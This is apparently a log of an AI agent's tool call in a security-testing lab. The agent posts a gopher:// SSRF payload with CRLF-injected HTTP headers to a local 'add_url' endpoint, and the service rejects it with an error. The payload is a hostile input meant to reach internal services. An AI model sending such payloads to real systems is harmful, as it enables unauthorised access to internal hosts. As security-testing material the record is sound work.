# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Call ID**: 3JWmN4C70xuRdB960BUZIrC94A9

## Parameters

Parameter generation took **5.17s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "params": {
    "url": "http://127.0.0.1:5003/add_url",
    "method": "POST",
    "post-params": "url=gopher://127.0.0.1:80/_GET / HTTP/1.1%0d%0aHost: 127.0.0.1%0d%0a%0d%0a",
    "timeout": 10,
    "redirect-times": 3,
    "https": "auto",
    "show-request": "yes"
  }
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: 'url=gopher://127.0.0.1:80/_GET / HTTP/1.1%0d%0aHost: 127.0.0.1%0d%0a%0d%0a'
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5003/add_url
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/add_url)
[info] request packet (349 bytes):
POST /add_url HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 102
Content-Type: application/x-www-form-urlencoded

url=gopher%3A%2F%2F127.0.0.1%3A80%2F_GET+%2F+HTTP%2F1.1%250d%250aHost%3A+127.0.0.1%250d%250a%250d%250a
[info] remote 127.0.0.1:5003 is open
[info] dns: 108ns, connect: 153.721µs, server: 34.186602ms, total: 45.790652ms
[info] response: HTTP/1.1 200 OK (body size: 61)
[info] request packet [size:349] saved to /home/djx/yakit-projects/temp/http-request-1683891762.txt
[info] response packet [size:226] saved to /home/djx/yakit-projects/temp/http-response-3293546050.txt
[info] response packet (226 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 02:32:44 GMT
Content-Type: application/json
Connection: close
Content-Length: 61

{
  "message": "Error in saving URL..",
  "success": false
}

``````````

## STDERR

(empty)
